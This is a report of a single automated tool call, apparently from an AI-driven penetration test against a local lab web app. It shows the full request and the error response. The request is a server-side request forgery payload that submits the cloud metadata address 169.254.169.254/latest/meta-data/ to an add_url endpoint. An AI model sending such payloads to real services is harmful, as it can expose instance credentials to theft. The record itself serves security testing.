# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-1
- **Identifier**: ssrf_test_meta_169
- **Call ID**: 3EOtFxZQuD6X6Sj61j5ifgbca6T

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=http://169.254.169.254/latest/meta-data/
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/add_url
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/add_url)
[info] request packet (302 bytes):
POST /add_url HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 56
Content-Type: application/x-www-form-urlencoded

url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F
[info] remote 127.0.0.1:5003 is open
[info] dns: 155ns, connect: 139.601µs, server: 3.090346884s, total: 3.102491101s
[info] response: HTTP/1.1 200 OK (body size: 61)
[info] request packet [size:302] saved to /home/djx/yakit-projects/temp/http-request-139667137.txt
[info] response packet [size:226] saved to /home/djx/yakit-projects/temp/http-response-917184147.txt
[info] response packet (226 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 29 May 2026 13:29:06 GMT
Content-Type: application/json
Connection: close
Content-Length: 61

{
  "message": "Error in saving URL..",
  "success": false
}

``````````

## STDERR

(empty)
